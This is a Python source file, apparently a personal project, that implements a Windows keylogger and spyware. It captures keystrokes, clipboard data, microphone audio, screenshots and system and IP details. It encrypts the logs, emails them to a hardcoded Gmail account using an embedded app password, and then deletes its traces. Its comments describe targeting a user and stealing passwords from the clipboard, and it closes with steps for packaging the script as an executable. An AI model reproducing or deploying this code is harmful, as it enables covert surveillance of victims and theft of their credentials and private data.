from email.mime.multipart import MIMEMultipart #creates email messages with multiple parts like plain text, html and attachments
from email.mime.text import MIMEText # handles email content in text format (html/plain)
from email.mime.base import MIMEBase #handles non text attachments like files
from email import encoders # encodes email attachments (base64 encoding)
import smtplib # sends email visa smtp, MIMEMultipart msgs thru services like gmail

import socket #enables low level networking, useful for tcp/ip, client-server.
import platform # gather details about the system (os, architecture, version)

import win32clipboard #copy-paste (windows)

from pynput.keyboard import Key, Listener #capturing keyboard events. Ideal for keylogging/ hotkey triggers

import time #delays, timestamps and time based ops
import os #os tasks like file nav, env var and executing system level commands

from scipy.io.wavfile import write #saves recorded audio files(.wav)
import sounddevice as sd #captures and plays sound from your mic or speakers (commonly used in audio recording apps)

from cryptography.fernet import Fernet #(symmetric encryption, encrypts files and msgs)

import getpass # securely captures user passwords, it won't echo it back to the terminal.
from requests import get # sends http get requests( fetch ip address/interact with web APIs)

from multiprocessing import Process, freeze_support #spawn multiple parallel processes, freeze_support is required when creating exe for win
from PIL import ImageGrab #screenshot

#keylogger
keys_information = "key_log.txt"
system_information = "systeminfo.txt"
clipboard_information = "clipboard.txt"
audio_information = "audio.wav"
screenshot_information = "screenshot.png"

keys_information_encrypt = "e_key_log.txt"
system_information_encrypt = "e_systeminfo.txt"
clipboard_information_encrypt ="e_clipboard.txt"

microphone_time = 10
time_iteration = 15
number_of_iterations_end = 3

email_address = "heheyapyapyap@gmail.com"
password = "trif twzo ylhp dzjl" #create a new dummy mail, generated unique password just for this project in app passwords

#lets say we want to add file path to a different location, we need to know the username of the specific user we are targeting,
#use getpass
username = getpass.getuser() #append to file path if you want to

toaddr = "heheyapyapyap@gmail.com"

key = "xo0DK1fWO3Y3dmfowmAFyYlzMNIGNHcSV8YBEIbmliA="

file_path = "C:\\Users\\kshit\\PycharmProjects\\Keylogger\\project"
extend = "\\" #to access log file, allows extension
file_merge = file_path + extend

#adding email functionality, refer geeks for geeks, not only send email but also add an attachment
def send_email(filename, attachment, toaddr):

    fromaddr = email_address
    #use multi internet mail extension Mime, used to format email msgs, char texts, attachments, videos, audios etc
    msg = MIMEMultipart()

    msg['From'] = fromaddr
    msg['To'] = toaddr
    msg['Subject'] = "Log File"
    body = "Body_of_the_mail"
    msg.attach(MIMEText(body, 'plain'))

    filename = filename
    attachment = open(attachment, 'rb') #open attachment, read the binary

    p = MIMEBase('application', 'octet-stream')

    #encode
    p.set_payload((attachment).read())
    encoders.encode_base64(p)

    #add header , attach the instance and then we can send the mail
    p.add_header("Content-Disposition", "attachment: filename= %s" % filename)

    msg.attach(p)

    s = smtplib.SMTP('smtp.gmail.com', 587)

    s.starttls()

    s.login(fromaddr, password)

    text = msg.as_string() #convert multipart msg to string
    s.sendmail(fromaddr, toaddr, text)
    s.quit()

send_email(keys_information, file_path + extend + keys_information, toaddr)

# get computer information
def computer_information(): #processor info, system info, machine, host name and pvt ip address
    with open(file_path + extend + system_information, "a") as f: #append to file and calling it f
        hostname = socket.gethostname()
        IPAddr = socket.gethostbyname(hostname)
        #get public ip using ipify only has a few tries then shuts down so use try catch
        try:
            public_ip = get("https://api.ipify.org").text #get info and convert to text
            f.write("Public IP Address: " + public_ip + '\n')

        except Exception: #accept any exception if public ip isnt received
            f.write("Couldn't get Public IP Address (most likely max query") #log it in file

        #using platform module
        f.write("Processor: " + (platform.processor()) + '\n')
        f.write("System: " + platform.system() + " " + platform.version() + '\n' )
        f.write("Machine: " + platform.machine() + '\n')
        f.write("Hostname: " + hostname + '\n')
        f.write("Private IP Address: " + IPAddr + "\n") #if in uni network or smth we can specify the target.

computer_information()


#clipboard info, copy pasting passwords email addresses, imp info so we can just get the clipboard info
def copy_clipboard():
    with open(file_path + extend + clipboard_information, "a") as f:
        #appending strings
        try:
            win32clipboard.OpenClipboard()
            pasted_data = win32clipboard.GetClipboardData()
            win32clipboard.CloseClipboard()

            f.write("Clipboard Data: \n" + pasted_data)

        except: #if data is image or audio we dont want the program to just stop
            f.write("Clipboard could not be copied")

copy_clipboard()

#mic and screenshot is left

#microphone
def microphone():
    #take in sampling frequency(in hz)
    fs = 44100
    #no. of seconds we want to record
    seconds = microphone_time

    myrecording = sd.rec(int(seconds * fs), samplerate=fs, channels=2)
    sd.wait()

    write(file_path + extend + audio_information, fs, myrecording)

microphone()


def screenshot():
    im = ImageGrab.grab()
    im.save(file_path + extend + screenshot_information)

screenshot()
    #testing testing 123123123123123


number_of_iterations = 0 #counter
currentTime = time.time() #gets the current time of when the keylogger is launched
stoppingTime = time.time() + time_iteration

#Timer for keylogger
#no. of iterations we want to go through lets say 3 iterations of each feature in 15s
while number_of_iterations < number_of_iterations_end:
    count = 0
    keys = []
    #each key will get appended

    def on_press(key):
        global keys, count, currentTime

        print(key)
        keys.append(key)
        count += 1
        currentTime = time.time()

        #add new keys
        if count >= 1:
            count = 0
            write_file(keys)
            keys =[]

    def write_file(keys): #write keys to specific file
        with open(file_path + extend + keys_information, "a") as f: #a appends
            #making it readable
            for key in keys:
                #removing all single quote with nothing (all keys will be logged like that
                k = str(key).replace("'","")
                if k.find("space") > 0:
                    f.write('\n')
                    f.close()

                elif k.find("Key") == -1:
                    f.write(k)
                    f.close()

    def on_release(key): #exit keylogger
        if key == Key.esc:
            return False
        if currentTime > stoppingTime:
            return False #now we have stopped our keylogger


    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

    #check if currentTime is > stoppingTime, to send out emails
    if currentTime > stoppingTime:

        with open(file_path + extend + keys_information, "w") as f:
            f.write(" ") #append empty string to file and clear content

        screenshot()
        send_email(screenshot_information, file_path + extend + screenshot_information, toaddr)

        copy_clipboard()

        number_of_iterations += 1

        currentTime = time.time()
        stoppingTime = time.time() + time_iteration

#encrypt our files, be stealth about your logs
files_to_encrypt = [file_merge + system_information, file_merge + clipboard_information, file_merge + keys_information]
encrypted_file_names = [file_merge + system_information_encrypt, file_merge + clipboard_information_encrypt, file_merge + keys_information_encrypt]


count = 0
#traverse through files and encrypt it
for encrypting_file in files_to_encrypt:
    #open each file and then encrypt with key to the new file and then send email of the encrypted file
    with open(files_to_encrypt(count), 'rb') as f: #read binary and call it f
        data = f.read()

    fernet = Fernet(key)
    encrypted = fernet.encrypt(data)

    #read, encrypt & append it to new file

    with open(encrypted_file_names(count), 'wb') as f:
        f.write(encrypted)

    send_email(encrypted_file_names(count), encrypted_file_names(count), toaddr)
    count += 1

time.sleep(120) #after each iteration, 2 min email sent with no interruption

#Clean up our tracks and delete files
delete_files = [system_information, clipboard_information, keys_information, screenshot_information, audio_information]
for file in delete_files:
    os.remove(file_merge + file)

# TWO options to make it into an executable
# -> with pyinstaller
# -> auto py to exe